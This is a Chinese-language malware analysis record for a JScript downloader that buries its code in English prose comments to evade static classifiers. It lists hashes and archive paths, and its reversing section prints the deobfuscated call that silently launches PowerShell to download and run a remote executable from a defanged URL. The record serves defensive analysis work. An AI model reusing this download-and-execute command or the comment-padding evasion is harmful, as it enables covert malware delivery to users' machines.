# [sample] 英文散文注释熵稀释混淆脚本下载器实样（原归档名 ProseObf-JXA-Dropper，fe77b6b0）

* **攻击类型**：高对抗词法混淆与熵稀释脚本下载器 · 利用大段英文文学散文 `/*...*/` 块注释包裹 62 字符查表数组与 `String.fromCharCode` 拼接，隐蔽调用 Windows `Shell.Application` 拉起 PowerShell 静默下载并执行远端 PE 载荷
* **活跃时间与地区**：2026-12-07 纳入本地归档分析（MalwareBazaar 跨平台脚本样本池）；原档案未披露具体受害地区、投递规模及涉案金额等定量指标
* **涉事软件与样本**：
  * **恶意家族与归档标识**：`ProseObf-JXA-Dropper`（历史归档曾标记为 `macOS/JXA` 凭据投放脚本；经本地静态剥离注释全量还原，实样载荷调用 `ActiveXObject("shell.application")` 与 `C:\Windows\system32\WindowsPowerShell\v1.0\powershell.exe`，属跨平台样本池收录的 **Windows WSH JScript 下载器**）
  * **文件体量与签名**：`69,168` 字节明文 `.js` 脚本（无代码签名，文件头魔数 `0x2f2a676f` 即 `/*going...`）
  * **远端投递 URL 与本地落盘路径（已去活）**：`hxxps://down[.]lianfamedical[.]com/out[.]exe` -> 落地路径 `C:\ProgramData\cb239b93eff\cb239b93eff.exe`
  * **SHA-256 哈希**：
    * 解包 `.js` 脚本：`fe77b6b060137fccf7b6e30e53cb57658c6d65de4d898f8e9360d43f8f8a824f`
    * 原始加密归档 `.zip`（`18,909` 字节）：`dc8461da219513209e5256cde9ec63c2c30057d663602de92e0e3d01337646eb`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Cross-Platform/malicious_samples/raw_archives/ProseObf-JXA-Dropper_fe77b6b06013_fe77b6b060137fccf7b6e30e53cb57658c6d65de4d898f8e9360d43f8f8a824f.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Cross-Platform/malicious_samples/payloads/ProseObf-JXA-Dropper_fe77b6b060137fcc.js`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：借助散文注释混淆脚本载体实施静态免杀投递

* **行为序列与强迫交互**：
  1. 攻击者将原本不足 15.5 KB 的核心下载代码切分为单字符字面量、40 位随机十六进制变量名与 `String.fromCharCode` 拼接片段，并在几乎每一个逗号、加号与语句间隙插入长达数万字节的英文动物小说片段（*White Sox* / *White Feet* 驯鹿故事摘录）作为 `/*...*/` 块注释，使文件总体积膨胀至 `69,168` 字节。
  2. 脚本本身无任何密码弹窗或界面交互，依赖社会工程投递诱导目标在本地脚本宿主环境中直接打开运行（历史文档曾关联跨平台/macOS JXA 归档，实际字节证实为面向 Windows `wscript`/`cscript` 宿主的 `.js` 载荷）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（文件首尾仅填充英文散文注释用于对抗词频与信息熵检测，非面向用户的界面诱骗文案）。

#### 阶段 2：去注释求值后静默派生 PowerShell 下载并延时执行二阶段 PE

* **行为序列与强迫交互**：
  1. 脚本运行后通过 `new ActiveXObject("shell.application").shellexecute(...)` 以隐藏窗口方式（第 5 参数 `0`，动词 `"open"`）静默启动 `C:\Windows\system32\WindowsPowerShell\v1.0\powershell.exe`。
  2. PowerShell 命令行首先执行 `Start-Sleep -Milliseconds 5000` 延时规避即时沙箱检测，随后创建目录 `C:\ProgramData\cb239b93eff`，并调用 `wget` 从 `hxxps://down[.]lianfamedical[.]com/out[.]exe` 拉取二阶段可执行文件保存为 `C:\ProgramData\cb239b93eff\cb239b93eff.exe`。
  3. 再次等待 `5000` 毫秒后，通过 `C:\Windows\System32\cmd.exe /C` 启动落地后的 `cb239b93eff.exe`。注：二阶段可执行体 `out.exe` 未随本单包 `.js` 一并落盘，其后续行为不在本样本静态字节证据覆盖范围内。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **散文注释膨胀与熵稀释手法**：
  * 原始脚本 `69,168` 字节中超过 **77%** 为正常英文文学块注释（`/*going farther away all the time...*/` 等），剥离全部 `/*...*/` 注释后核心有效 JavaScript 仅余 `15,477` 字节，旨在拉低信息熵并干扰基于 N-gram / 词频统计的静态脚本分类器。
  * 标识符采用 40 位随机十六进制命名：`d8a417bcd899bd0dd7278f8441d2497d5b2f61a2e`（62 字符乱序映射表）、`x9530715dc73723a1ad2cd9bc8471b48b0da643ad`（未使用占位变量）与 `x2f98f2b9f316fe619cc484e7b220142ced7999b5`。
* **去注释与静态数组查表还原（实测提取自 `fe77b6b0...js`）**：
  * 剥离注释前片段示例：
    ```javascript
    /*going farther away all the time and never find our way back to the big*/var d8a417bcd899bd0dd7278f8441d2497d5b2f61a2e = new Array(/*Mothers usually lose their horns...*/'Z'/*...*/,/*'Mother, what is the starvation moon?'*/'b'/*...*/,...);
    ```
  * 静态索引与 `String.fromCharCode` 拼接完全还原后的实际调用逻辑（已对 URL 去活）：
    ```javascript
    // 62 字符查表数组索引还原等价结果（非运行输出）
    new ActiveXObject("shell.application").shellexecute(
      "C:\\Windows\\system32\\WindowsPowerShell\\v1.0\\powershell.exe",
      " -Command Start-Sleep -Milliseconds 5000; mkdir C:\\ProgramData\\cb239b93eff ; wget hxxps://down[.]lianfamedical[.]com/out[.]exe -OutFile C:\\ProgramData\\cb239b93eff\\cb239b93eff.exe; Start-Sleep -Milliseconds 5000; C:\\Windows\\System32\\cmd.exe /C C:\\ProgramData\\cb239b93eff\\cb239b93eff.exe",
      "",
      "open",
      0
    );
    ```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本篇由原样本归档记录及本地实样静态剥离注释逆向整理；所属本地目录保留原归档文件名 `[sample] macOS_MB_ProseCommentObfuscated_JXADropper_fe77b6b0.md`，内容已依据字节实证修正其实际目标宿主平台）
* **真实下载样本**：
  * **来源池**：MalwareBazaar 本地恶意库（归档密码 `infected`） · 解包 `.js` 实样 SHA-256：`fe77b6b060137fccf7b6e30e53cb57658c6d65de4d898f8e9360d43f8f8a824f`（加密归档 `.zip` SHA-256：`dc8461da219513209e5256cde9ec63c2c30057d663602de92e0e3d01337646eb`）
  * **本地样本总库原始归档**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Cross-Platform/malicious_samples/raw_archives/ProseObf-JXA-Dropper_fe77b6b06013_fe77b6b060137fccf7b6e30e53cb57658c6d65de4d898f8e9360d43f8f8a824f.zip`
  * **本地样本总库解包实样**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Cross-Platform/malicious_samples/payloads/ProseObf-JXA-Dropper_fe77b6b060137fcc.js`
  * **本地历史归档路径**：[fe77b6b060137fccf7b6e30e53cb57658c6d65de4d898f8e9360d43f8f8a824f.js](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/fe77b6b060137fcc/fe77b6b060137fccf7b6e30e53cb57658c6d65de4d898f8e9360d43f8f8a824f.js)（原始归档：`c:\my_huawei\端安全检测智能体\无障碍权限诱导攻击\datasets\mac\malware\malwarebazaar\fe77b6b060137fccf7b6e30e53cb57658c6d65de4d898f8e9360d43f8f8a824f.zip`）
